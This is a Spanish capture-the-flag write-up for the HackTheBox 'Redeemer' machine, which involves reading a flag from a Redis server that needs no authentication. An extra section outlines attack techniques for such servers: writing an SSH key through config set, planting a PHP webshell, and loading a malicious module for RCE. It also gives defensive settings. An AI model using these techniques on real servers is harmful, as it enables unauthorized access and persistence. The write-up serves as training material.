# Redeemer — HTB Starting Point (Tier 0)

**SO:** Linux · **Dificultad:** Very Easy · **Tema:** Redis

## Resumen
Servidor **Redis** (base de datos en memoria) expuesto **sin autenticación**. Te conectas, listas las claves y lees la flag.

## Pasos

**1. Escaneo**
```bash
nmap -sV -Pn <IP>
```
Puerto **6379** (Redis) abierto.

**2. Conectar con el cliente de Redis**
```bash
redis-cli -h <IP>
```
(`-h` = hostname. Si falta el cliente: `sudo apt install redis-tools`.)

**3. Ver info y bases de datos**
```
info
```
En la sección **Keyspace** se ve la base de datos (db0) y el número de claves.

**4. Seleccionar la BD y listar claves**
```
select 0
keys *
```

**5. Leer la flag**
```
get flag
```

## Lección
Redis sin contraseña = cualquiera lee (o escribe) sus datos. Configuración por defecto insegura.

**OWASP:** A05:2021 – Security Misconfiguration

---

## Extra: enumeración y ataque de Redis (kit completo del tema)

**Puerto:** 6379.

**Conexión y comandos básicos:**
```bash
redis-cli -h <IP>              # conectar (-p para otro puerto)
```
```
info                  # info y estadísticas (sección Keyspace = bases de datos)
info server           # versión, SO
select <n>            # elegir base de datos (0, 1, ...)
keys *                # listar todas las claves
get <clave>           # leer el valor de una clave
type <clave>          # tipo de dato de una clave
config get dir        # directorio de trabajo de Redis
config get dbfilename # nombre del archivo de volcado
```

**Técnicas de ataque (si Redis corre sin auth y con permisos):**
- **Escribir clave SSH** → `config set dir /home/user/.ssh` + `config set dbfilename authorized_keys` + guardar tu clave pública como valor → `save`. Luego entras por SSH.
- **Webshell** → mismo truco apuntando `dir` al webroot y `dbfilename` a un `.php`.
- **Module load / RCE** → en versiones vulnerables se puede cargar un módulo malicioso para ejecución de comandos.

> Todas dependen de permisos y de que no haya `requirepass`. En Redeemer solo hacía falta **leer** (`keys *` + `get`).

**Defensa:** poner `requirepass`, escuchar solo en localhost (`bind 127.0.0.1`), no exponer el 6379 a la red.
